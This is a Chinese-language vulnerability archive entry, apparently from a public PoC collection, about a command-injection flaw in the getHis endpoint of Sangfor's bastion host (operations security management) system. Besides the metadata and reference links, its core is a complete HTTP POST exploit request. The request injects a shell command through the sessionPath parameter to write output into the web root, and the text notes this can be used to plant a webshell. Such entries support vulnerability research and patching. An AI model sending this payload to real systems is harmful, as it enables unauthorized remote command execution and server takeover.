---
title: 深信服运维安全管理系统 getHis 远程代码执行漏洞
cve: ''
severity: 严重
type: 命令注入
vendor: 深信服
product: 深信服运维安全管理系统
published: '2026-01-15'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2026-10675.html
biupoc_url: https://poc.biu.life/ti/rRHsK1the8Frd1FkOWalb78Zo67G-8QAWGkkELxenf6PFSjPwkoYd6r_Vl4Qoz-QCrqIm87vQZwD2agf06LVaZbTJ_mwK8mtNaYYW-M6-uiMMJgYy457yIM0N_o
references:
- https://github.com/master-abc/cve/issues/11
- https://www.sangfor.com.cn/sec_center/details/5802e177c6a84e1eb7389809936a13fc
- https://www.sentinelone.com/vulnerability-database/cve-2025-15500/
- https://nvd.nist.gov/vuln/detail/CVE-2025-15501
- https://radar.offseq.com/threat/cve-2025-15500-os-command-injection-in-sangfor-ope-5c54cb5a
- https://blog.csdn.net/murphysec/article/details/149082475
- https://vuldb.com/?id.340346
---

# 深信服运维安全管理系统 getHis 远程代码执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rRHsK1the8Frd1FkOWalb78Zo67G-8QAWGkkELxenf6PFSjPwkoYd6r_Vl4Qoz-QCrqIm87vQZwD2agf06LVaZbTJ_mwK8mtNaYYW-M6-uiMMJgYy457yIM0N_o) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：命令注入
- **影响产品**：深信服运维安全管理系统
- **收录日期**：2026-01-15
- **PoC 状态**：Public

## 描述

深信服运维安全管理系统接口 getHis未对传入的参数进行校验，导致在堡垒机设备服务器执行任意命令，可写入webshell获取服务器远程控制权限。

## PoC

```http
POST /isomp-protocol/protocol/getHis HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 76
User-Agent: Mozilla/5.0 (iPhone; CPU iPhone OS 6_1_6 like Mac OS X) AppleWebKit/535.2 (KHTML, like Gecko) CriOS/32.0.842.0 Mobile/91M133 Safari/535.2
Accept-Encoding: gzip, deflate, br
Accept: */*
Connection: keep-alive

sessionPath=;id>/usr/local/tomcat/webapps/isomp-protocol/cBnIp2Ky.txt;&sid=1
```

独立文件：[`pocs/2026/2026_深信服运维安全管理系统-gethis-远程代码执行漏洞.http`](../../pocs/2026/2026_深信服运维安全管理系统-gethis-远程代码执行漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2026-10675.html
- https://github.com/master-abc/cve/issues/11
- https://www.sangfor.com.cn/sec_center/details/5802e177c6a84e1eb7389809936a13fc
- https://www.sentinelone.com/vulnerability-database/cve-2025-15500/
- https://nvd.nist.gov/vuln/detail/CVE-2025-15501
- https://radar.offseq.com/threat/cve-2025-15500-os-command-injection-in-sangfor-ope-5c54cb5a
- https://blog.csdn.net/murphysec/article/details/149082475
- https://vuldb.com/?id.340346
